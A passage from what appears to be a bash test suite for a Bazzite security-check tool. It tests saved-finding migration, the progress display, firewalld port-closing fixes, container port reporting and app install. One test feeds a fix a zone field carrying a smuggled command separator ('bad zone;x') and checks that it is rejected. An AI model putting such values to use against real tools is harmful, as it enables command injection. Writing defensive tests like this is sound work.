        [[ "$ka" == "$kb" && "$ka" == $'caf\xc3\xa9 \xc2\x85x%2C1' && "$(LC_ALL=C.UTF-8 _item_text "$ka")" == "$n" && "$(LC_ALL=C _item_text "$kb")" == "$n" \
           && "$(LC_ALL=C.UTF-8 _item_key $'caf\xc3\xa9')" == $'caf\xc3\xa9' ]] && echo "item-key-same-in-every-locale"
        KS="$W/exp-keys"; rm -rf "$KS"; mkdir -p "$KS"; STATE_DIR="$KS"; KEPT_FILE=""; kept_load
        _kept_save "check_t7"$'\t'"P [${k5},${k1}]"$'\t2026-12-18\t\t' && kept_load
        [[ ${#KEPT[@]} -eq 1 && $KEPT_BAD -eq 0 ]] && _csv_has "$(_entry_items "${!KEPT[*]}")" "$k5" && echo "item-key-control-chars-saved"
        # (A file an earlier version wrote: no expected-keys beside it.)
        rm -f "$KS/expected-keys"; printf 'check_t8\tP [a;b,c]\t2026-12-01\t\t\n' > "$KS/expected"; kept_load
        F_SEV=(medium); F_CHECK=(check_t8); F_TITLE=(P); F_STATE=(open); F_KEYX=("a%2Cb,c")
        (( KEPT_OLD_KEYS )) && _expected_item_saved 0 "a,b" && _KEPT_MIGRATE=1 && _kept_migrate
        [[ -n "${KEPT[$'check_t8\tP [a%2Cb,c]']+x}" && ${#KEPT[@]} -eq 1 ]] && grep -qxF $'check_t8\tP [a%2Cb,c]\t2026-12-01\t\t' "$KS/expected" \
            && [[ -f "$KS/expected-keys" ]] && echo "item-key-old-entries-carried-over"
        # Once a check's entries are recorded as this version's (its line in
        # expected-keys), an item is read as it is written: a literal "a;b"
        # is not the item "a,b".
        printf 'check_t9\tQ [a;b]\t2026-12-01\t\t\n' > "$KS/expected"; printf 'check_t9\n' >> "$KS/expected-keys"; kept_load
        F_SEV=(medium); F_CHECK=(check_t9); F_TITLE=(Q); F_STATE=(open); F_KEYX=("a%2Cb")
        ! _kept_old_form check_t9 && ! _expected_item_saved 0 "a,b" && _expected_item_saved 0 "a;b" && _kept_migrate \
            && [[ -n "${KEPT[$'check_t9\tQ [a;b]']+x}" && ${#KEPT[@]} -eq 1 ]] && grep -qxF $'check_t9\tQ [a;b]\t2026-12-01\t\t' "$KS/expected" \
            && echo "item-key-old-form-only-before-first-save"
        # An entry of a check that did not run may still have items the old
        # way: only the checks that ran are recorded in expected-keys, and
        # the other one's old items are still matched.
        rm -f "$KS/expected-keys"; CHECK_STATUS=()
        printf 'check_t8\tP [a;b,c]\t2026-12-01\t\t\ncheck_t10\tZ [x;y]\t2026-12-01\t\t\n' > "$KS/expected"; kept_load
        F_SEV=(medium); F_CHECK=(check_t8); F_TITLE=(P); F_STATE=(open); F_KEYX=("a%2Cb,c"); _KEPT_MIGRATE=1
        _kept_migrate; kept_load
        [[ -n "${KEPT[$'check_t8\tP [a%2Cb,c]']+x}" && -n "${KEPT[$'check_t10\tZ [x;y]']+x}" && "$(cat "$KS/expected-keys")" == check_t8 ]] && (( KEPT_OLD_KEYS )) \
            && ! _kept_old_form check_t8 && _kept_old_form check_t10 \
            && F_CHECK=(check_t10) && F_TITLE=(Z) && F_KEYX=("x%2Cy") && _expected_item_saved 0 "x,y" \
            && echo "expected-keys-only-without-old-items"
        # A SUID file's item has "(" and ")" ("PATH (owner mode inode size
        # ctime)"): found again by its check, that check is recorded all the
        # same; a check that did not run is not.
        rm -f "$KS/expected-keys"; si="/usr/bin/x (root 4755 12 34 56)"
        printf 'check_suid_files\tS [%s]\t2026-12-01\t\t\ncheck_t10\tZ [x;y]\t2026-12-01\t\t\n' "$si" > "$KS/expected"; kept_load
        F_SEV=(medium); F_CHECK=(check_suid_files); F_TITLE=(S); F_STATE=(open); F_KEYX=("$si"); CHECK_STATUS=(["check_suid_files"]=fail); _KEPT_MIGRATE=1
        _kept_migrate; kept_load
        [[ "$(cat "$KS/expected-keys")" == check_suid_files ]] && ! _kept_old_form check_suid_files && _kept_old_form check_t10 && (( KEPT_OLD_KEYS )) \
            && _kept_match 0 > /dev/null && echo "expected-keys-suid-item-and-unrun-check"
        # A file this version starts is read as written for every check.
        rm -rf "$KS"; mkdir -p "$KS"; kept_load
        _kept_save "check_t8"$'\t'"P [a%2Cb]"$'\t2026-12-01\t\t' && [[ "$(cat "$KS/expected-keys")" == all ]] && kept_load && (( ! KEPT_OLD_KEYS )) \
            && ! _kept_old_form check_t10 && echo "expected-keys-all-for-a-new-file"
        CHECK_STATUS=()
    )

    # Progress: the bar shows finished checks scaled to 90%, so it never
    # reads 100% while a check still runs; the slow malware scan holds at
    # 90% with a note; 100% comes only when everything is done.
    (
        exec {_PROGRESS_FD}> "$W/progress.txt"; _PROGRESS_BACKEND=window; _PROGRESS_STEPS=10; QUIET=1
        ui_progress_set 1 "First"; ui_progress_set 10 "Last"; ui_progress_set 10 "Malware scan (ClamAV)" slow
        ui_progress_stop
        mapfile -t pl < "$W/progress.txt"
        [[ "${pl[0]%%$'\t'*}" == 0 && "${pl[1]%%$'\t'*}" == 81 && "${pl[2]}" == $'90\t1\tMalware scan (ClamAV)\tThis can take several minutes. The bar moves on when it is done.' \
           && "${pl[3]}" == $'100\t0\tDone\t' && "${pl[4]}" == QUIT && ${#pl[@]} -eq 5 ]] && echo "progress-90-until-done"
        # A busy indicator (a fix being applied): no steps, no 100%.
        exec {_PROGRESS_FD}> "$W/busy.txt"; _PROGRESS_BACKEND=window; _PROGRESS_STEPS=0; ui_progress_stop
        [[ "$(cat "$W/busy.txt")" == QUIT ]] && echo "busy-no-percent"
    )

    # On a terminal, Enter takes the given default of a three-way question.
    ( source "$HERE/../lib/ui.sh"   # ui_choice3 is stubbed above
      UI_MODE="tty"; _tty_read() { echo ""; }
      ui_choice3 "<html>q" "" Start Change Quit "" y 2>/dev/null; a=$?
      ui_choice3 "<html>q" "" Apply Skip Stop 2>/dev/null; b=$?
      [[ $a -eq 0 && $b -eq 1 ]] && echo "choice3-tty-default" )

    # A port the firewall lets other devices reach is offered to the fix
    # (the dev server); a port entry nothing uses (the helper's E record) is
    # the zone's entry fix; ports a service opens are not.
    (
        F_SEV=(); F_CHECK=(); F_TITLE=(); F_DETAIL=(); F_MANUAL=(); F_FIX=(); F_STATE=()
        F_NOW=(); F_AFTER=(); F_WARN=(); F_VERIFY=(); F_RECHECK=()
        FINDINGS_FILE=""; USE_SHARING=0; CURRENT_CHECK=check_listening_services
        # lib/fwreach.py (a stand-in): devzone opens 3000 to everyone, the
        # rest is closed; its entry 8000/tcp is unused (removing it closes
        # the port).
        fwr_fake closed
        _fwr_gate_narrow() { printf 'ok\tnarrow\n'; }
        _fwr_run() {
            local it
            printf 'S\tengine\tnft\t\nS\tfirewalld\trunning\t2.5.2\tnftables\tdevzone\n'
            printf 'E\tdevzone\t8000/tcp\tstale\t\n'
            for it in ${1//,/ }; do
                if [[ "$it" == *:3000 ]]; then
                    printf 'L\t%s\topen\t0\nW\t%s\tzone\tdevzone\tenp5s0\tipv4\tany\tport 3000/tcp\n' "${it%%:*}" "${it%%:*}"
                else
                    printf 'L\t%s\tclosed\t0\n' "${it%%:*}"
                fi
            done
        }
        _fwr_reset
        check_listening_services
        for i in "${!F_TITLE[@]}"; do printf '%s|%s|%s\n' "${F_TITLE[$i]}" "${F_FIX[$i]}" "${F_AFTER[$i]}"; done > "$W/close.txt"
        grep -qF '|blocked by the firewall' < <(grep -F '1 service(s) can be reached from your network|fix_close_ports 3000/tcp\|node' "$W/close.txt") \
            && grep -qF 'The firewall opens 1 port(s) that nothing uses|fix_close_ports devzone\|8000/tcp\|' "$W/close.txt" \
            && ! grep -qF '47984/tcp' "$W/close.txt" && ! grep -qF '9000/tcp' "$W/close.txt" \
            && ! grep -qF '1720/udp' "$W/close.txt" && echo "exposed-port-fix-offered"
        _fw_running() { return 0; }
        ui_checklist() { return 0; }        # nothing Expected: every port is closed
        apply_change() { printf '%s\n--\n%s\n' "$1" "$2" > "$W/close-fix.txt"; }
        fix_close_ports "devzone|3000/tcp|node"
        r=$(_q 'rule port port="3000" protocol="tcp" reject')
        grep -qF -- "_fc --permanent --policy=bsc-block --add-rich-rule=${r}" "$W/close-fix.txt" \
            && grep -qF -- "_fc --policy=bsc-block --add-rich-rule=${r}" "$W/close-fix.txt" \
            && grep -qxF -- "if _bsc_added p1; then _fc --permanent --policy=bsc-block --remove-rich-rule=${r} || true; fi" "$W/close-fix.txt" \
            && ! grep -q -- '--zone=' "$W/close-fix.txt" \
            && ! grep -q -- '--reload' < <(sed -n '/^--$/,$p' "$W/close-fix.txt") && echo "close-ports-fix-and-undo"
        # The entry is removed now, and from the saved settings only when it
        # is there (a runtime-only entry); an odd line is never used.
        fix_close_ports "devzone|8000/tcp|nothing listening now" "bad zone;x|8001/tcp|evil"
        grep -qxF '_fcq --zone=devzone --query-port=8000/tcp && { _fz_c1=1; _fc --zone=devzone --remove-port=8000/tcp; }' "$W/close-fix.txt" \
            && grep -qxF '_fcq --permanent --zone=devzone --query-port=8000/tcp && { _fz_c2=1; _fc --permanent --zone=devzone --remove-port=8000/tcp; }' "$W/close-fix.txt" \
            && grep -qF -- '--zone devzone --removed port:8000/tcp --closed 8000/tcp' "$W/close-fix.txt" \
            && ! grep -q 'evil\|8001' "$W/close-fix.txt" && echo "runtime-only-port-and-bad-zone"
    )

    # What lib/fwreach.py says, as the listening-services check reads it: a
    # loopback socket counts when other devices may reach it (route_localnet
    # on, or not read: "unknown" is shown as may be reachable, never hidden,
    # and left to manual steps); a forwarded port and a socket the helper cannot
    # be sure of go to manual steps; saved settings that differ are said;
    # the helper runs once for the check and the sockets it asks about. The
    # fix copies a device's accept before the block, and leaves the
    # forwarded port to manual steps.
    (
        F_SEV=(); F_CHECK=(); F_TITLE=(); F_DETAIL=(); F_MANUAL=(); F_FIX=(); F_STATE=()
        F_NOW=(); F_AFTER=(); F_WARN=(); F_VERIFY=(); F_RECHECK=(); F_AFFECT=(); F_KEYX=()
        FINDINGS_FILE=""; USE_SHARING=0; CURRENT_CHECK=check_listening_services; CHECK_NOTE=()
        _stale_port_entries() { :; }
        _listeners() { printf 'tcp\t127.0.0.1\t6000\tapp\t1\tlo\ntcp\t127.0.0.1\t6001\tapp2\t2\tlo\ntcp\t0.0.0.0\t3000\tnode\t3\ntcp\t0.0.0.0\t8765\tweb\t4\n'; }
        _fwr_run() {
            local it id
            echo x >> "$RW/fwr-calls"
            printf 'S\tengine\tnft\t\nS\tfirewalld\trunning\t2.5.2\tnftables\tpublic\nD\tzone public: ports\n'
            for it in ${1//,/ }; do
                id=${it%%:*}
                case "$it" in
                    *:127.0.0.1:6000) printf 'L\t%s\topen\t0\nW\t%s\tzone\tpublic\teth0\tipv4\tany\tport range 1025-65535/tcp\n' "$id" "$id" ;;
                    *:127.0.0.1:6001) printf 'L\t%s\tunknown\t0\n' "$id" ;;
                    *:3000) printf 'L\t%s\topen\t0\nW\t%s\tzone\tpublic\teth0\tipv4\tany\tport range 1025-65535/tcp\nW\t%s\tzone\thome\teth0\tipv4\t192.168.1.20/32\trich rule\nK\t%s\trule priority="-2" family="ipv4" source address="192.168.1.20" port port="3000" protocol="tcp" accept\n' "$id" "$id" "$id" "$id" ;;
                    *:8765) printf 'L\t%s\topen\t0\nW\t%s\tdnat\tzone public\teth0\tipv4\tany\tforwarded port 8080/tcp\n' "$id" "$id" ;;
                esac
            done
        }
        _fwr_gate() { printf 'ok\tuse\n'; }
        : > "$RW/fwr-calls"; _fwr_reset
        check_listening_services
        _reachable tcp 0.0.0.0 3000 && _reachable tcp 127.0.0.1 6001 && n1=$(grep -c . "$RW/fwr-calls")
        [[ "${F_TITLE[0]}" == "4 service(s) can be reached from your network" && "${n1:-}" == 1 \
           && "${F_DETAIL[0]}" == *"- 6000/tcp  app (pid 1)  on 127.0.0.1: other devices can reach it although it listens on this PC only (route_localnet is on); from any address (zone 'public', port range 1025-65535/tcp)"* \
           && "${F_DETAIL[0]}" == *"- 3000/tcp  node (pid 3)  on 0.0.0.0: from any address (zone 'public', port range 1025-65535/tcp); from 192.168.1.20/32 (zone 'home', rich rule)"* \
           && "${F_DETAIL[0]}" == *"- 8765/tcp  web (pid 4)  on 0.0.0.0: through forwarded port 8080/tcp (zone public): remove the forward-port by hand"* \
           && "${F_DETAIL[0]}" == *"The saved firewall settings differ from what runs now (zone public: ports)"* \
           && "${F_DETAIL[0]}" == *"- 6001/tcp  app2 (pid 2)  on 127.0.0.1: other devices may reach it although it listens on this PC only (route_localnet is on or could not be read)"* \
           && "${F_FIX[0]}" != *6001* && "${F_AFTER[0]}" == *"6001/tcp"*"(manual)"* \
           && "${F_FIX[0]}" == *"6000/tcp"* && "${F_FIX[0]}" == *"3000/tcp"* && "${F_FIX[0]}" != *8765* \
           && "${F_AFTER[0]}" == *"8765/tcp: listen on 127.0.0.1 only (manual)"* ]] && echo "listeners-read-from-helper"
        CHANGE_WARN=()
        ui_checklist() { return 0; }        # nothing Expected
        apply_change() { printf '%s\n--\n%s\n' "$1" "$2" > "$RW/fwr-fix.txt"; printf '%s\n' "${CHANGE_WARN[@]}" > "$RW/fwr-warn.txt"; }
        fix_close_ports "3000/tcp|node (pid 3)|3000/tcp node|3" "8765/tcp|web (pid 4)|8765/tcp web|4"
        k=$(_q 'rule priority="-2" family="ipv4" source address="192.168.1.20" port port="3000" protocol="tcp" accept')
        r=$(_q 'rule priority="-1" port port="3000" protocol="tcp" reject')
        grep -qF -- "--permanent --policy=bsc-block --add-rich-rule=${k}" "$RW/fwr-fix.txt" \
            && grep -qF -- "--permanent --policy=bsc-block --add-rich-rule=${r}" "$RW/fwr-fix.txt" \
            && ! grep -q 'port=\\"8765' "$RW/fwr-fix.txt" \
            && grep -qF 'left to manual steps|Not blocked, left to manual steps: 8765/tcp (reached through a forwarded port: remove the forward-port by hand)' "$RW/fwr-warn.txt" \
            && grep -qF 'devices keep access|' "$RW/fwr-warn.txt" && [[ "$(grep -c . "$RW/fwr-calls")" == 2 ]] \
            && echo "port-fix-keeps-devices-and-leaves-forwards"
        rm -f "$RW/fwr-calls" "$RW/fwr-fix.txt" "$RW/fwr-warn.txt"
    )

    # Jellyfin in root's Podman: conmon holds the published 8096, and the
    # container's own firewall rules send what comes in on to it (a W record
    # of kind forward). Never "blocked": listed once, by the containers check
    # when it is run (Docker here, or development use), else here, with where
    # it goes; expected with the media use; the port fix leaves it alone.
    (
        FINDINGS_FILE=""; USE_SHARING=0; USE_DEV=0; USE_MEDIA=0; CURRENT_CHECK=check_listening_services
        fwd_clear() { F_SEV=(); F_CHECK=(); F_TITLE=(); F_DETAIL=(); F_MANUAL=(); F_FIX=(); F_STATE=(); F_NOW=(); F_AFTER=()
                      F_WARN=(); F_VERIFY=(); F_RECHECK=(); F_AFFECT=(); F_KEYX=(); CHECK_NOTE=(); _FEATURE_SEEN=(); }
        _stale_port_entries() { :; }; _has_docker() { return 1; }; _proc_owner() { echo "$U"; }
        _listeners() { printf 'tcp\t0.0.0.0\t8096\tconmon\t5300\n'; }
        _media_servers() { printf 'jellyfin\tJellyfin runs in a container\tctr cid:0123456789ab cport:0123456789ab:8096/tcp\n'; }
        _ctr_ps_load() { _CTR_OUT=(["podman"]=$'jellyfin\t0.0.0.0:8096->8096/tcp'); }
        fwr_fake unknown $'forward\t10.88.0.2\teth0\tipv4\tany\tport 8096/tcp'
        fwd_to="forwarded to a container or another device at 10.88.0.2 (port 8096/tcp), so the port rules for this PC do not decide who reaches it"
        fwd_clear; check_listening_services
        [[ "${F_TITLE[*]}" == "1 service(s) can be reached from your network" && -z "${F_FIX[0]}" \
           && "${F_DETAIL[0]}" == *"- 8096/tcp  conmon (pid 5300) for container jellyfin  on 0.0.0.0 - Jellyfin media server in a container: may be reachable: ${fwd_to}"$'\n'* \
           && "${F_AFTER[0]}" == "only reachable from this PC, or not forwarded any more (manual)" && "${F_KEYX[0]}" == *8096* \
           && "${CHECK_NOTE["check_listening_services"]}" != *"blocked by the firewall"* ]] && echo "forwarded-container-port-not-blocked"
        USE_MEDIA=1; fwd_clear; check_listening_services
        [[ ${#F_TITLE[@]} -eq 0 && "${CHECK_NOTE["check_listening_services"]}" == *"Expected: 8096/tcp Jellyfin media server in a container (may be reachable: ${fwd_to})"* ]] \
            && echo "forwarded-media-port-expected-with-use"
        USE_DEV=1; USE_MEDIA=0; fwd_clear; check_listening_services
        [[ ${#F_TITLE[@]} -eq 0 && "${CHECK_NOTE["check_listening_services"]}" == *"Expected: 8096/tcp Container port (see the containers check) - Jellyfin media server (may be reachable: ${fwd_to})"* ]] \
            && echo "forwarded-port-left-to-the-containers-check"
        ui_checklist() { return 0; }        # nothing Expected
        apply_change() { echo applied > "$RW/fwd-fix.txt"; }
        print_status() { printf '%s\n' "$2" >> "$RW/fwd-said.txt"; }
        rm -f "$RW/fwd-fix.txt" "$RW/fwd-said.txt"
        fwd_rc=0; fix_close_ports "8096/tcp|conmon (pid 5300)|8096/tcp conmon|1" || fwd_rc=$?
        [[ $fwd_rc -eq 1 && ! -e "$RW/fwd-fix.txt" ]] \
            && grep -qF "left to manual steps: 8096/tcp (it may be reachable: ${fwd_to}; publish it on 127.0.0.1 only, or remove that port forward)" "$RW/fwd-said.txt" \
            && echo "forwarded-port-not-offered-a-block"
        rm -f "$RW/fwd-fix.txt" "$RW/fwd-said.txt"
    )

    # Jellyfin in a rootless container: its port comes in as any program's
    # does. Without the media use it is a problem the port fix can block;
    # Expected with the media use, or when it is marked; the same with
    # development use or Docker, and no problem of the containers check too.
    (
        FINDINGS_FILE=""; USE_SHARING=0; USE_DEV=0; USE_MEDIA=0; CURRENT_CHECK=check_listening_services
        rl_clear() { F_SEV=(); F_CHECK=(); F_TITLE=(); F_DETAIL=(); F_MANUAL=(); F_FIX=(); F_STATE=(); F_NOW=(); F_AFTER=()
                     F_WARN=(); F_VERIFY=(); F_RECHECK=(); F_AFFECT=(); F_KEYX=(); CHECK_NOTE=(); _FEATURE_SEEN=(); }
        _stale_port_entries() { :; }; _has_docker() { return "$RL_DOCKER"; }; _proc_owner() { echo "$U"; }
        _proc_exe() { echo /usr/libexec/podman/rootlessport; }
        _listeners() { printf 'tcp\t0.0.0.0\t8096\trootlessport\t5300\n'; }
        _media_servers() { printf 'jellyfin\tJellyfin runs in a container\tctr cid:0123456789ab cport:0123456789ab:8096/tcp\n'; }
        _ctr_ps_load() { _CTR_OUT=(["podman"]="" ["rootless"]=$'jellyfin\t0.0.0.0:8096->8096/tcp'); }
        DESKTOP_USER="$U"; RL_DOCKER=1; fwr_fake open
        rl_key="8096/tcp /usr/libexec/podman/rootlessport"
        rl_clear; check_listening_services
        [[ "${F_TITLE[*]}" == "1 service(s) can be reached from your network" && "${F_FIX[0]}" == "fix_close_ports 8096/tcp"* \
           && "${F_DETAIL[0]}" == *"- 8096/tcp  rootlessport (pid 5300) for ${U}'s container jellyfin  on 0.0.0.0 - Jellyfin media server in a container: from any address (zone 'FedoraWorkstation', port range 1025-65535/tcp)"$'\n'* \
           && "${F_KEYX[0]}" == "$rl_key" && "${CHECK_NOTE["check_listening_services"]}" != *"containers check"* ]] && echo "rootless-port-is-a-problem-with-a-fix"
        # Marked Expected, it is; an earlier version's mark of the bare port
        # was another program's (it never listed a container's port).
        ( STATE_DIR="$W/rl-state"; rm -rf "$STATE_DIR"; mkdir -p "$STATE_DIR"; KEPT_FILE=""; KEPT=(); log() { :; }
          rl_head=$'check_listening_services\t# service(s) can be reached from your network'
          printf '%s [%s]\t2026-12-01\t\t%s\n' "$rl_head" "$rl_key" "${F_SEV[0]}" > "$STATE_DIR/expected"
          CHECK_STATUS=(["check_listening_services"]=fail); kept_load; kept_apply; r1="${F_STATE[0]}"
          rl_clear; check_listening_services
          printf '%s [8096/tcp]\t2026-12-01\t\t%s\n' "$rl_head" "${F_SEV[0]}" > "$STATE_DIR/expected"
          KEPT_FILE=""; KEPT=(); kept_load; kept_apply
          [[ "$r1" == expected && "${F_STATE[0]}" == open ]] && grep -qF '[8096/tcp]' "$STATE_DIR/expected" ) && echo "rootless-port-expected-only-when-marked"
        USE_MEDIA=1; rl_clear; check_listening_services
        [[ ${#F_TITLE[@]} -eq 0 && "${CHECK_NOTE["check_listening_services"]}" == *"Expected: 8096/tcp Jellyfin media server in a container"$'\n'* ]] \
            && echo "rootless-media-port-expected-with-use"
        # Development use, then Docker: one problem, of this check.
        USE_MEDIA=0; rl_ok=1
        for rl_n in 1 2; do
            USE_DEV=$((2 - rl_n)); RL_DOCKER=$((2 - rl_n))
            rl_clear; check_listening_services
            [[ "${F_TITLE[*]}" == "1 service(s) can be reached from your network" && "${F_FIX[0]}" == "fix_close_ports 8096/tcp"* && "${F_KEYX[0]}" == "$rl_key" ]] || rl_ok=0
            rl_clear; CURRENT_CHECK=check_containers; check_containers; CURRENT_CHECK=check_listening_services
            [[ "${F_TITLE[*]}" != *rootless* && "${CHECK_NOTE["check_containers"]}" == *"Rootless containers of ${U} that publish ports: jellyfin: 0.0.0.0:8096. "* ]] || rl_ok=0
        done
        [[ $rl_ok -eq 1 ]] && echo "rootless-port-listed-once"
    )

    # The app install: a root-owned copy, a menu entry for everyone that
    # runs it, the command, and an older per-user entry removed. Removing
    # the app keeps the copy while the weekly timer still uses it.
    (
        DESKTOP_USER="$U"; UI_MODE="none"
        _as_desktop_user() { _as_user "$DESKTOP_USER" "$@"; }   # stubbed above
        ui_yesno() { return 0; }; ui_msg() { :; }; ui_error() { echo "ERR $*"; }
        old="$UH/.local/share/applications/bazzite-security-check.desktop"
        runuser -u "$U" -- mkdir -p "$(dirname "$old")"
        runuser -u "$U" -- touch "$old"
        install_app
        exe="$INSTALL_DIR/$(basename "$TOOL")"
        [[ -x "$exe" && "$(stat -c %U:%G "$exe")" == root:root && "$(stat -c %a "$INSTALL_DIR/lib")" == 755 ]] \
            && grep -qx "Exec=$exe --gui" "$APP_DESKTOP" && grep -qx "Exec=$exe --gui --undo" "$APP_DESKTOP" \
            && grep -qx "Icon=bazzite-security-check" "$APP_DESKTOP" && [[ -f "$APP_ICON_DIR/bazzite-security-check.svg" && -f "$APP_ICON_22/bazzite-security-check-symbolic.svg" && -f "$INSTALL_DIR/ui/app.py" && -f "$INSTALL_DIR/release-signers" ]] \
            && [[ "$(readlink "$APP_BIN")" == "$exe" && ! -e "$old" ]] \
            && ! installed_copy_outdated && echo "app-installed"
        _timer_installed() { return 0; }
        uninstall_app
        [[ ! -e "$APP_DESKTOP" && ! -e "$APP_BIN" && ! -e "$APP_ICON_DIR/bazzite-security-check.svg" && -d "$INSTALL_DIR" ]] && echo "app-removed-copy-kept"
        _timer_installed() { return 1; }
        _remove_copy
        [[ ! -e "$INSTALL_DIR" ]] && echo "copy-removed-when-unused"
    )

    # What the Plasma window needs (PySide6, Kirigami): installing the app
    # offers to add it - layered with rpm-ostree, or with dnf - and
    # remembers what it added, so removing the app can offer to remove it.
    (
        STATE_DIR="$W/fe-state"; mkdir -p "$STATE_DIR"; RUN_LOG="$W/fe.log"; : > "$RUN_LOG"
        DESKTOP_USER="$U"; DESKTOP_ENV=kde; IS_OSTREE=1; UI_MODE=none; FIX_MODE=confirm
        mkdir -p "$W/fe-qml/kirigami"; _KIRIGAMI_GLOB="$W/fe-qml/kirigam[i]"
        RPMOSTREE_JSON='{"deployments":[{"booted":true,"requested-packages":[]}]}'
        PYSIDE=no; HAVE="rpm-ostree"; ANSWER=0; PKG_RC=0; RPM_E=0; RPM_HAVE=""; INTER=yes
        _have() { [[ " $HAVE " == *" $1 "* ]]; }
        _as_desktop_user() { [[ "$1" == python3 ]] || return 0; case $PYSIDE in yes) return 0 ;; crash) return 1 ;; *) return 3 ;; esac; }
        # Like the real rpm-ostree, whose option parser finds no package after "--".
        rpm-ostree() { echo "rpm-ostree $*" >> "$W/fe-pkg"
                       [[ " $* " == *" -- "* ]] && { echo "error: usage error: At least one PACKAGE must be specified" >&2; return 1; }
                       return "$PKG_RC"; }
        dnf() { echo "dnf $*" >> "$W/fe-pkg"; return "$PKG_RC"; }
        rpm() {
            if [[ "$1" == -q ]]; then
                [[ " $RPM_HAVE " == *" ${*: -1} "* ]] && return 0
                [[ " $* " == *" --quiet "* ]] || echo "package ${*: -1} is not installed"
                return 1
            fi
            echo "rpm $*" >> "$W/fe-pkg"
            case $RPM_E in
                1) if [[ "${LC_ALL:-}" == C ]]; then printf 'error: Failed dependencies:\n\tkf6-kirigami is needed by (installed) neochat\n'
                   else printf 'Fehler: Fehlgeschlagene Abhängigkeiten:\n\tkf6-kirigami wird benötigt von (installiert) neochat\n'; fi ;;
                2) echo "error: can't create transaction lock on /var/lib/rpm/.rpm.lock (Resource temporarily unavailable)" ;;
            esac
            [[ $RPM_E -eq 0 ]]
        }
        ANSWER_ANYWAY=1
        ui_yesno() { printf '%s|%s|%s|%s\n' "$2" "$3" "$4" "$5" >> "$W/fe-asked"; printf '%s\n' "$1" > "$W/fe-text"
                     [[ "$2" == "Remove anyway" ]] && return "$ANSWER_ANYWAY"; return "$ANSWER"; }
        ui_msg() { echo "MSG ${1//$'\n'/ }" >> "$W/fe-msg"; }; ui_error() { echo "ERR ${1//$'\n'/ }" >> "$W/fe-msg"; }
        ui_busy_start() { :; }; ui_busy_stop() { :; }; ui_interactive() { [[ $INTER == yes ]]; }
        fe_clear() { : > "$W/fe-pkg"; : > "$W/fe-asked"; : > "$W/fe-msg"; }
        fe_case() { fe_clear; install_front_end; }
        # PySide6 missing on Bazzite: asked (a change: careful, Enter and nobody answering mean "Not now"), layered, recorded.
        fe_case
        [[ "$_FRONT_RESULT" == restart && "$(cat "$W/fe-pkg")" == "rpm-ostree install --idempotent python3-pyside6" \
           && "$(cat "$W/fe-asked")" == "Install|Not now|n|careful" && "$(_front_pkgs_recorded)" == python3-pyside6 \
           && -e "$STATE_DIR/front-end-offered" ]] && echo "front-end-layered-on-install"
        # Kirigami missing too: both, in one transaction.
        rm -rf "$W/fe-qml/kirigami"; fe_case
        [[ "$(cat "$W/fe-pkg")" == "rpm-ostree install --idempotent python3-pyside6 kf6-kirigami" ]] \
            && grep -q "Install them now? They and the Qt libraries they need" "$W/fe-text" && [[ "$(_front_result_text)" == *"python3-pyside6, kf6-kirigami are added"* ]] && echo "front-end-kirigami-too"
        mkdir -p "$W/fe-qml/kirigami"; rm -f "$STATE_DIR/front-end-packages" "$STATE_DIR/front-end-offered"
        # Declined: nothing installed, nothing recorded, remembered as answered.
        ANSWER=1; fe_case
        [[ "$_FRONT_RESULT" == declined && ! -s "$W/fe-pkg" && -z "$(_front_pkgs_recorded)" && -e "$STATE_DIR/front-end-offered" ]] && echo "front-end-declined"
        ANSWER=0; rm -f "$STATE_DIR/front-end-offered"
        # Already layered and waiting for the restart: not asked again.
        RPMOSTREE_JSON='{"deployments":[{"staged":true,"requested-packages":["python3-pyside6"]},{"booted":true,"requested-packages":[]}]}'; fe_case
        [[ "$_FRONT_RESULT" == restart && ! -s "$W/fe-asked" && ! -s "$W/fe-pkg" ]] && echo "front-end-pending-not-asked"
        # Layered in the running image and still missing: no question, no restart promised.
        RPMOSTREE_JSON='{"deployments":[{"booted":true,"requested-packages":["python3-pyside6"]}]}'; fe_case
        [[ "$_FRONT_RESULT" == broken && ! -s "$W/fe-asked" && ! -s "$W/fe-pkg" && "$(_front_result_text)" == "python3-pyside6 is installed, yet"* ]] && echo "front-end-layered-but-broken"
        RPMOSTREE_JSON='{"deployments":[{"booted":true,"requested-packages":[]}]}'; rm -f "$STATE_DIR/front-end-offered"
        # rpm-ostree fails: the error is shown, nothing recorded, asked again next time.
        PKG_RC=1; fe_case
        [[ "$_FRONT_RESULT" == failed && -z "$(_front_pkgs_recorded)" && ! -e "$STATE_DIR/front-end-offered" ]] \
            && grep -q "^ERR rpm-ostree install .* did not finish (exit 1)" "$W/fe-msg" && echo "front-end-failure-shown"
        PKG_RC=0
        # Everything there, or not a Plasma desktop: nothing asked.
        PYSIDE=yes; fe_case; r1=$_FRONT_RESULT; PYSIDE=crash; fe_case; r2=$_FRONT_RESULT; PYSIDE=no; DESKTOP_ENV=gnome; fe_case
        [[ "$r1" == none && "$r2" == none && "$_FRONT_RESULT" == none && ! -s "$W/fe-asked" ]] && echo "front-end-nothing-to-do"
        # A probe that could not run offers nothing at all, not even Kirigami.
        DESKTOP_ENV=kde; PYSIDE=crash; rm -rf "$W/fe-qml/kirigami"; [[ -z "$(_front_end_missing)" ]] && echo "front-end-probe-unknown-offers-nothing"
        mkdir -p "$W/fe-qml/kirigami"; PYSIDE=no
        DESKTOP_ENV=kde
        # No desktop user: root's python3 is tried (here it has no PySide6).
        DESKTOP_USER=""; python3() { [[ "$1 $2" == "-I -c" ]] && return 3; command python3 "$@"; }
        [[ "$(_front_end_missing)" == python3-pyside6 ]] && echo "front-end-probe-without-desktop-user"; unset -f python3; DESKTOP_USER="$U"
        # The probe itself: no PySide6 is 3; a PySide6 that is there but does not load (a library or module it needs) is not.
        mkdir -p "$W/fakeps/PySide6"; : > "$W/fakeps/PySide6/__init__.py"
        r0=0; python3 -I -c "$_PYSIDE_MISSING_PROBE" 2>/dev/null || r0=$?
        echo 'raise ImportError("libQt6Qml.so.6: cannot open shared object file")' > "$W/fakeps/PySide6/QtQml.py"
        r1=0; ( cd "$W/fakeps" && python3 -c "$_PYSIDE_MISSING_PROBE" ) 2>/dev/null || r1=$?
        echo 'import shiboken6' > "$W/fakeps/PySide6/QtQml.py"
        r2=0; ( cd "$W/fakeps" && python3 -c "$_PYSIDE_MISSING_PROBE" ) 2>/dev/null || r2=$?
        [[ "$r0 $r1 $r2" == "3 4 4" ]] && echo "front-end-probe-only-missing-pyside" || echo "probe gave $r0 $r1 $r2"
        # Fedora without rpm-ostree: dnf, in use from the next start; an image without rpm-ostree, or no tool: told.
        IS_OSTREE=0; HAVE="dnf rpm-ostree"; fe_case
